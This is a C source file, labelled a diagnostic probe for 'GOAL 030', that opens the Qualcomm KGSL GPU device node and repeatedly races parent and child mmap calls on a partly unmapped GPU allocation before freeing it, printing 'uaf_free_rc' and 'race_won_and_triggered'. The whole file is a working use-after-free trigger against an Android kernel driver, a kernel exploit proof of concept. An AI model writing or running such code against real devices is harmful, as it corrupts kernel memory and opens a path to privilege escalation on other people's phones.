/* Disposable diagnostic probe for GOAL 030 — original code, no device identifiers. */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/wait.h>

struct kgsl_gpumem_alloc_id {
    unsigned int id;
    unsigned int flags;
    unsigned long size;
    unsigned long mmapsize;
    unsigned long gpuaddr;
    unsigned long __pad[2];
};

struct kgsl_gpumem_free_id {
    unsigned int id;
    unsigned int pad;
};

#define IOCTL_KGSL_GPUMEM_ALLOC_ID 0xc0300934UL
#define IOCTL_KGSL_GPUMEM_FREE_ID  0x40080935UL
#define ITERS 256

struct barrier {
    unsigned int count;
};

struct child_result {
    unsigned char ok;
    unsigned char err;
};

static int g_fd;
static off_t g_off;
static long g_full;
static struct barrier *g_bar;

int main(void) {
    const unsigned long pg = 4096;

    setvbuf(stdout, NULL, _IONBF, 0);

    g_fd = open("/dev/kgsl-3d0", O_RDWR | O_CLOEXEC);
    printf("open_rc=%d\n", g_fd);
    if (g_fd < 0) {
        printf("open_errno=%d\n", errno);
        return 1;
    }

    g_bar = mmap(NULL, pg, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (g_bar == MAP_FAILED) {
        printf("bar_mmap_errno=%d\n", errno);
        close(g_fd);
        return 1;
    }

    for (int it = 0; it < ITERS; it++) {
        struct kgsl_gpumem_alloc_id req;
        struct kgsl_gpumem_free_id fre;
        void *m1;
        int rc;

        memset(&req, 0, sizeof(req));
        req.size = 3 * pg;
        rc = ioctl(g_fd, IOCTL_KGSL_GPUMEM_ALLOC_ID, &req);
        if (rc != 0) {
            printf("iter%d alloc_rc=%d errno=%d\n", it, rc, errno);
            break;
        }

        g_off = (off_t)req.id << 12;
        g_full = (long)(req.mmapsize ? req.mmapsize : (3 * pg));
        if (g_full < 3 * (long)pg) {
            printf("iter%d mmapsize_small=%ld\n", it, g_full);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        m1 = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
        if (m1 == MAP_FAILED) {
            printf("iter%d mmap1_errno=%d\n", it, errno);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        munmap((char *)m1 + pg, pg);
        munmap(m1, pg);

        __atomic_store_n(&g_bar->count, 0, __ATOMIC_SEQ_CST);

        int res[2];
        if (pipe(res) < 0) {
            printf("iter%d pipe_errno=%d\n", it, errno);
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        pid_t p = fork();
        if (p < 0) {
            printf("iter%d fork_errno=%d\n", it, errno);
            close(res[0]); close(res[1]);
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            break;
        }

        if (p == 0) {
            close(res[0]);
            __atomic_add_fetch(&g_bar->count, 1, __ATOMIC_SEQ_CST);
            while (__atomic_load_n(&g_bar->count, __ATOMIC_SEQ_CST) < 2) {
                sched_yield();
            }

            void *mc = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
            struct child_result r;
            r.ok = (mc != MAP_FAILED) ? 1 : 0;
            r.err = r.ok ? 0 : (unsigned char)errno;
            write(res[1], &r, sizeof(r));
            close(res[1]);

            usleep(200000);
            if (mc != MAP_FAILED) {
                munmap(mc, g_full);
            }
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            _exit(0);
        }

        close(res[1]);
        __atomic_add_fetch(&g_bar->count, 1, __ATOMIC_SEQ_CST);
        while (__atomic_load_n(&g_bar->count, __ATOMIC_SEQ_CST) < 2) {
            sched_yield();
        }

        void *mp = mmap(NULL, g_full, PROT_READ | PROT_WRITE, MAP_SHARED, g_fd, g_off);
        int okp = (mp != MAP_FAILED);
        int ep = okp ? 0 : errno;

        int st = 0;
        waitpid(p, &st, 0);
        struct child_result r = {0, 0};
        read(res[0], &r, sizeof(r));
        close(res[0]);

        printf("iter%d parent=%d(%d) child=%d(%d)\n",
               it, okp ? 1 : -1, ep, r.ok ? 1 : 0, r.err);

        if (okp && r.ok) {
            memset(&fre, 0, sizeof(fre));
            fre.id = req.id;
            int frc = ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
            printf("uaf_free_rc=%d errno=%d\n", frc, frc ? errno : 0);
            if (mp != MAP_FAILED) {
                munmap(mp, g_full);
            }
            munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
            printf("race_won_and_triggered iter=%d\n", it);
            break;
        }

        if (mp != MAP_FAILED) {
            munmap(mp, g_full);
        }
        munmap((char *)m1 + 2 * pg, g_full - 2 * (long)pg);
        memset(&fre, 0, sizeof(fre));
        fre.id = req.id;
        ioctl(g_fd, IOCTL_KGSL_GPUMEM_FREE_ID, &fre);
    }

    printf("done\n");
    munmap(g_bar, pg);
    close(g_fd);
    return 0;
}
